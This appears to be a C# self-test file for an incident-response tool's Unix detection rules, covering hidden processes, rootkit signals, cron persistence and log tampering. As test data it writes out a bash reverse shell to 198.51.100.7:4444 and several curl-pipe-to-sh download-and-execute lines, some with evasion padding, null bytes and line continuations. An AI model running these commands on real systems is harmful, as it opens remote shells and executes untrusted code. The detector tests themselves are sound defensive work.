#if INCLUDE_TESTS
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using IR_Collect.Analysis;
using IR_Collect.Analysis.Correlation;
using IR_Collect.Analysis.Correlation.Normalizers;

namespace IR_Collect.Tests
{
    public static partial class IRCollectSelfTests
    {
        private const string R4Shell = "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1";

        private static bool UnixR4_hidden_conflict_preserves_signal()
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "live_response/process/running_processes_full_paths.txt", "/proc/4321/exe -> /tmp/.m/miner (deleted)\n");
                R3Write(root, "live_response/process/ls_-l_proc_pid_cwd.txt", "/proc/4321/cwd -> /home/bob\n/proc/4321/cwd -> /tmp/.m\n");
                R3Write(root, "live_response/process/hidden_pids_for_ps_command.txt", "4321\n");
                List<Fact> facts = R3Links(root, new List<string>());
                GuidedHuntResult hunt = R3Hunt(facts);
                GuidedHuntRuleMatch conflict = hunt.RuleMatches.Single(m => m.Id == "GH-UNIX-PROC-CONFLICT-001");
                return facts.Count == 4 && facts.All(f => f.Details.Contains("link_conflict=1")) &&
                    R3Has(hunt, "GH-UNIX-ROOTKIT-001", "High") && conflict.Severity == "Medium" &&
                    !conflict.Summary.Contains("/tmp/.m/miner (deleted)") && conflict.Summary.Contains("/home/bob") &&
                    conflict.Evidence.Count <= 5 && conflict.Evidence[0].Contains("/tmp/.m") &&
                    R3Has(hunt, "GH-UNIX-PROC-002", "High") && !hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-PROC-003");
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR4_priority_cap_keeps_late_miner()
        {
            string root = R3Folder();
            try
            {
                string text = string.Concat(Enumerable.Repeat("/proc/4321/exe -> /usr/bin/b1\n", 4));
                text += "/proc/4321/exe -> /tmp/staging\n/proc/4321/exe -> /usr/bin/deleted (deleted)\n/proc/4321/exe -> /tmp/.m/miner (deleted)\n";
                R3Write(root, "live_response/process/running_processes_full_paths.txt", text);
                R3Write(root, "live_response/process/hidden_pids_for_ps_command.txt", "4321\n");
                var warnings = new List<string>();
                List<Fact> facts = R3Links(root, warnings);
                GuidedHuntResult hunt = R3Hunt(facts);
                string csv = File.ReadAllText(Path.Combine(root, ArtifactNames.UacProcessLinksCsv));
                return facts.Count(f => f.Source == "UacProcessLink") == 4 && csv.Contains("/tmp/.m/miner") &&
                    csv.Contains("/usr/bin/deleted") && csv.Contains("/tmp/staging") && !warnings.Any(w => w.Contains("per-PID limit")) &&
                    hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-ROOTKIT-001" && m.Severity == "High" &&
                        m.Summary.Contains("/tmp/.m/miner") && m.Summary.Contains("(+1 more candidates)") &&
                        m.Summary.Contains("candidates may include forged lines"));
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR4_forged_nonhidden_and_clean_deleted()
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "live_response/process/running_processes_full_paths.txt", "/proc/1/exe -> /usr/lib/systemd/systemd\n/proc/1/exe -> /tmp/forged (deleted)\n");
                GuidedHuntResult hunt = R3Hunt(R3Links(root, new List<string>()));
                if (hunt.RuleMatches.Any(m => m.Severity == "High") || !R3Has(hunt, "GH-UNIX-PROC-CONFLICT-001", "Medium")) return false;
                Fact clean = CreateFact("clean", DateTime.MinValue, "UacProcessLink", "ProcessExeLink", "ProcessId", "9", "Path", "/dev/shm/clean");
                clean.Details = "deleted=true; source=live_response/process/running_processes_full_paths.txt";
                return R3Has(R3Hunt(new List<Fact> { clean }), "GH-UNIX-PROC-002", "High");
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR4_deleted_state_conflicts()
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "live_response/process/running_processes_full_paths.txt", "/proc/7/exe -> /usr/bin/sshd\n/proc/7/exe -> /usr/bin/sshd (deleted)\n");
                R3Write(root, "live_response/process/ls_-l_proc_pid_cwd.txt", "/proc/7/cwd -> /tmp\n");
                List<Fact> facts = R3Links(root, new List<string>());
                if (!facts.All(f => f.Details.Contains("link_conflict=1"))) return false;
                // Also exercise conflict discovery on legacy facts lacking the intake flag.
                foreach (Fact fact in facts)
                    fact.Details = fact.Details.Replace("link_conflict=1", "link_conflict=0")
                        .Replace("exe_conflict=1", "exe_conflict=0").Replace("cwd_conflict=1", "cwd_conflict=0");
                GuidedHuntResult hunt = R3Hunt(facts);
                return R3Has(hunt, "GH-UNIX-PROC-CONFLICT-001", "Medium") &&
                    R3Has(hunt, "GH-UNIX-PROC-003", "Medium") && !hunt.RuleMatches.Any(m => m.Id == "GH-UNIX-PROC-002");
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR4_planted_ps_real_intake()
        {
            string root = R3Folder();
            try
            {
                string ps = "PID USER ELAPSED COMMAND\n4242 root 00:01 /tmp/payload\n";
                R3Write(root, "[root]/tmp/live_response/process/running_processes_full_paths.txt", ps);
                R3Write(root, "live_response/process/ls_-l_proc_pid_exe.txt", ps);
                R3Write(root, "live_response/process/ls_-l_proc_pid_cwd.txt", ps);
                CaseData c = CaseManager.LoadCaseFromFolder(root);
                c.FactStore = FactStore.BuildFromCase(c);
                return !c.FactStore.Facts.Any(f => f.Source == "Process") &&
                    !GuidedHuntPack.Evaluate(c, true).RuleMatches.Any(m => m.Id.StartsWith("GH-UNIX-PROC", StringComparison.Ordinal));
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR4_nested_roots_rejected()
        {
            string root = R3Folder();
            try
            {
                foreach (string nested in new[] { "[root]/tmp", "[root]x", "chkrootkit/n" })
                {
                    R3Write(root, nested + "/uac.log", "UAC version: 3.1.0\n");
                    R3Write(root, nested + "/live_response/process/running_processes_full_paths.txt", "/proc/5555/exe -> /tmp/nested (deleted)\n");
                    R3Write(root, nested + "/live_response/process/hidden_pids_for_ps_command.txt", "5555\n");
                    R3Write(root, nested + "/live_response/process/ps.txt", "PID USER ELAPSED COMMAND\n5555 root 00:01 /tmp/nested\n");
                }
                CaseData c = CaseManager.LoadCaseFromFolder(root);
                c.FactStore = FactStore.BuildFromCase(c);
                return !c.FactStore.Facts.Any(f => f.Source == "Process" || f.Source == "UacProcessLink" || f.Source == "UacHiddenProcess");
            }
            finally { TryDeleteDir(root); }
        }

        private static bool R4Periodic(string name, string body, bool high, string detail)
        {
            string root = R3Folder();
            try
            {
                R3Write(root, "[root]/etc/cron.daily/" + name, body);
                var warnings = new List<string>();
                UacPersistenceDeriver.DeriveInto(root, root, warnings);
                List<Fact> facts = UacPersistenceNormalizer.ToFacts(Path.Combine(root, ArtifactNames.UacPersistenceCsv));
                return R3Has(R3Hunt(facts), "GH-UNIX-PERSIST-001", "High") == high &&
                    (detail == null || facts.Any(f => f.Details.Contains(detail))) &&
                    (detail != "body_scan_incomplete=1" || warnings.Any(w => w.Contains("body_scan_incomplete=1")));
            }
            finally { TryDeleteDir(root); }
        }

        private static bool UnixR4_periodic_prefers_persistence_category()
        {
            return R4Periodic("update", "journalctl --rotate\n" + R4Shell, true, "body_category=reverse-shell");
        }

        private static bool UnixR4_periodic_evasion_variants()
        {
            string download = "curl -s http://198.51.100.7/a | sh";
            return R4Periodic("update.sh", download, true, "run_parts_debian_skips=1") &&
                R4Periodic("padded", string.Concat(Enumerable.Repeat("#" + new string('x', 100) + "\n", 700)) + download, true, "body_category=download-exec") &&
                R4Periodic("manyblank", new string('\n', 2100) + download, true, "body_line=2101") &&
                R4Periodic("longline", download + new string(' ', 5000), true, "body_scan_incomplete=1") &&
                R4Periodic("nulbyte", ":\0\n" + download, true, "body_line=2") &&
                R4Periodic("cont", "curl -s http://198.51.100.7/a \\\n | sh", true, "body_line=1") &&
                R4Periodic("var", "P=sh; curl -s http://198.51.100.7/a | $P", true, "body_category=download-exec") &&
                R4Periodic(".placeholder", download, false, null);
        }

        private static bool UnixR4_periodic_limits_report_incomplete()
        {
            return R4Periodic("binary", new string('\0', 8192) + R4Shell, true, "body_binary_like=1") &&
                R4Periodic("bytes", new string('#', 1024 * 1024 + 1) + "\n" + R4Shell, false, "body_scan_incomplete=1") &&
                R4Periodic("joins", string.Concat(Enumerable.Repeat("echo \\\n", 9)), false, "body_scan_incomplete=1");
        }

        private static bool UnixR4_periodic_attribute_failure_isolated()
        {
            string root = R3Folder();
            bool outside = false;
            try
            {
                R3Write(root, "[root]/etc/cron.daily/bad", R4Shell);
                R3Write(root, "[root]/etc/cron.daily/good", R4Shell);
                UacPersistenceDeriver.TestPeriodicAttributes = delegate(string path)
                {
                    if (!path.StartsWith(root, StringComparison.OrdinalIgnoreCase)) outside = true;
                    if (Path.GetFileName(path) == "bad") throw new IOException("test attribute failure");
                    return File.GetAttributes(path);
                };
                var warnings = new List<string>();
                UacPersistenceDeriver.DeriveInto(root, root, warnings);
                List<Fact> facts = UacPersistenceNormalizer.ToFacts(Path.Combine(root, ArtifactNames.UacPersistenceCsv));
                return !outside && facts.Count == 1 && R3Has(R3Hunt(facts), "GH-UNIX-PERSIST-001", "High") &&
                    warnings.Any(w => w.Contains("test attribute failure"));
            }
            finally { UacPersistenceDeriver.TestPeriodicAttributes = null; TryDeleteDir(root); }
        }

        private static bool UnixR4_log_redirection_literals()
        {
            return new[] { "echo '> /var/log/auth.log'", "echo \">/var/log/auth.log\"", "echo \\> /var/log/auth.log", "sh -c \"echo '> /var/log/auth.log'\"" }
                .All(s => GuidedHuntPack.MatchSuspiciousUnixCommand(s) == null) &&
                GuidedHuntPack.MatchSuspiciousUnixCommand("echo '' > /var/log/auth.log") == "log-tamper";
        }

        private static bool UnixR4_account_transport_and_family()
        {
            string[] ids = { "useradd", "useradd", "useradd", "adduser", "addgroup", "adduser" };
            string[] transports = { "syslog", "stdout", "journal", "syslog", "journal", "" };
            string[] exes = { "/usr/sbin/useradd", "/usr/sbin/useradd", "/usr/sbin/groupadd", "/usr/bin/perl", "/usr/bin/perl", "/usr/bin/perl" };
            for (int i = 0; i < ids.Length; i++)
            {
                Fact fact = CreateFact("account" + i, DateTime.MinValue, "UacJournalEvent", "JournalAccountChange",
                    "User", "uid:0", "JournalExe", exes[i], "JournalComm", ids[i], "Transport", transports[i]);
                fact.Details = "identifier=" + ids[i];
                if (!R3Has(R3Hunt(new List<Fact> { fact }), "GH-UNIX-ACCT-003", i == 0 || i == 3 || i == 4 ? "Medium" : "Low")) return false;
            }
            return true;
        }

        private static bool UnixR4_evidence_trailing_backslash()
        {
            Fact fact = CreateFact("slash", DateTime.MinValue, "UacProcessLink", "ProcessExeLink", "ProcessId", "9", "Path", "/tmp/end\\");
            fact.Details = "deleted=true; source=live_response/process/running_processes_full_paths.txt";
            GuidedHuntRuleMatch match = R3Hunt(new List<Fact> { fact }).RuleMatches.Single(m => m.Id == "GH-UNIX-PROC-002");
            return match.Summary.Contains("\"/tmp/end\\\\\"") && match.Evidence.Any(e => e.Contains("/tmp/end\\\\\""));
        }
    }
}
#endif
